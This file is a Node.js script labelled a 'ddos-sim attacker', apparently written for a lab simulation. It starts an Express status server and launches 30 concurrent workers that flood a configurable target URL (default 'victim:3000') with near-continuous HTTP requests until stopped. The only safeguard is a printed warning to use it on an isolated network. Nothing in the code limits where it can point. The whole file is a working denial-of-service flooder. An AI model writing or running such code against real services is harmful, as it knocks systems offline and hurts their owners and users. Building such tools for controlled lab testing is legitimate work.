#!/usr/bin/env node
// Express-wrapped ddos-sim attacker
// - Starts an Express server and keeps it running.
// - Launches continuous attack workers that run until process shutdown.
// - TARGET from env (default http://victim:3000/), CONCURRENCY, RATE_MS, LOG_INTERVAL_MS configurable.
// - Exposes a /status endpoint with live stats and a /stop endpoint to request graceful shutdown.

const express = require('express');
const http = require('http');
const https = require('https');
const { URL } = require('url');
const os = require('os');

const app = express();

// Configuration (env or defaults)
const TARGET = process.env.TARGET || 'http://victim:3000/';
const CONCURRENCY = Number(process.env.CONCURRENCY || 30);
const RATE_MS = Number(process.env.RATE_MS || 0.5); // approx per-worker delay
const LOG_INTERVAL_MS = Number(process.env.LOG_INTERVAL_MS || 5000);
const EXPRESS_PORT = Number(process.env.PORT || 3001);

let running = true;
let requestsSent = 0;
let requestsSucceeded = 0;
let requestsFailed = 0;
let workersStarted = false;

console.log(`ddos-sim attacker starting on host ${os.hostname()}`);
console.log(`Target: ${TARGET}  concurrency:${CONCURRENCY}  rate_ms:${RATE_MS}`);
console.log('*** SAFETY: Run only in an isolated host-only/internal lab network. Do NOT run on the public Internet. ***\n');

// Parse target URL
let parsedUrl;
try {
  parsedUrl = new URL(TARGET);
} catch (e) {
  console.error('Invalid TARGET URL:', TARGET);
  process.exit(1);
}

const isHttps = parsedUrl.protocol === 'https:';
const transport = isHttps ? https : http;
const agent = isHttps ? new https.Agent({ keepAlive: false }) : new http.Agent({ keepAlive: false });

// Perform a single HTTP GET to TARGET, return result object
function doRequest() {
  return new Promise((resolve) => {
    const opts = {
      hostname: parsedUrl.hostname,
      port: parsedUrl.port || (isHttps ? 443 : 80),
      path: parsedUrl.pathname + (parsedUrl.search || ''),
      method: 'GET',
      timeout: 3000,
      agent
    };

    const req = transport.request(opts, (res) => {
      // consume body but ignore content
      res.on('data', () => {});
      res.on('end', () => resolve({ ok: true, statusCode: res.statusCode }));
    });

    req.on('error', (err) => {
      resolve({ ok: false, error: err.message });
    });

    req.on('timeout', () => {
      req.destroy();
      resolve({ ok: false, error: 'timeout' });
    });

    req.end();
  });
}

// approximate small delays; for ms < 1 we yield with setImmediate
function sleepApprox(ms) {
  if (!ms || ms <= 0) return Promise.resolve();
  if (ms < 1) {
    return new Promise((resolve) => setImmediate(resolve));
  }
  return new Promise((resolve) => setTimeout(resolve, Math.round(ms)));
}

// Worker loop: continuously issue requests while `running` is true
async function worker(id) {
  let localCount = 0;
  while (running) {
    localCount++;
    requestsSent++;
    const r = await doRequest();
    if (r.ok) requestsSucceeded++;
    else requestsFailed++;

    await sleepApprox(RATE_MS);

    // occasional yield for fairness
    if ((localCount & 0x3FF) === 0) await new Promise((r) => setImmediate(r));
  }
  // worker exiting
  return localCount;
}

// Start all workers (non-blocking)
function startWorkers() {
  if (workersStarted) return;
  workersStarted = true;
  console.log(`Starting ${CONCURRENCY} worker(s)...`);
  for (let i = 0; i < CONCURRENCY; i++) {
    worker(i).then((localCount) => {
      console.log(`worker ${i} stopped (local requests: ${localCount})`);
    }).catch((err) => {
      console.error(`worker ${i} error:`, err);
    });
  }
}

// Express endpoints
app.get('/', (req, res) => {
  res.send('ddos-sim attacker running\n');
});

app.get('/status', (req, res) => {
  res.json({
    hostname: os.hostname(),
    target: TARGET,
    concurrency: CONCURRENCY,
    rate_ms: RATE_MS,
    running,
    requestsSent,
    requestsSucceeded,
    requestsFailed
  });
});

// optional: request graceful shutdown via HTTP POST/GET (useful in controlled lab)
app.post('/stop', (req, res) => {
  if (!running) return res.status(200).send('Already stopping\n');
  running = false;
  res.send('Shutdown requested\n');
});

// periodic logger
let loggerInterval = null;
function startLogger() {
  loggerInterval = setInterval(() => {
    console.log(`[stats] sent=${requestsSent} succ=${requestsSucceeded} fail=${requestsFailed} running=${running}`);
  }, LOG_INTERVAL_MS);
}
function stopLogger() {
  if (loggerInterval) {
    clearInterval(loggerInterval);
    loggerInterval = null;
  }
}

// graceful shutdown helper
async function shutdown() {
  if (!running) return;
  console.log('Shutdown requested — stopping workers gracefully...');
  running = false;
  stopLogger();

  // wait briefly for workers to exit naturally
  await new Promise((r) => setTimeout(r, 1000));

  console.log(`[final stats] sent=${requestsSent} succ=${requestsSucceeded} fail=${requestsFailed}`);
  // allow some time for logs to flush
  setTimeout(() => process.exit(0), 200);
}

// signal handlers
process.on('SIGINT', () => {
  console.log('SIGINT received');
  shutdown();
});
process.on('SIGTERM', () => {
  console.log('SIGTERM received');
  shutdown();
});

// Start Express server and workers
app.listen(EXPRESS_PORT, () => {
  console.log(`Express server listening on port ${EXPRESS_PORT}`);
  startLogger();
  startWorkers();
});

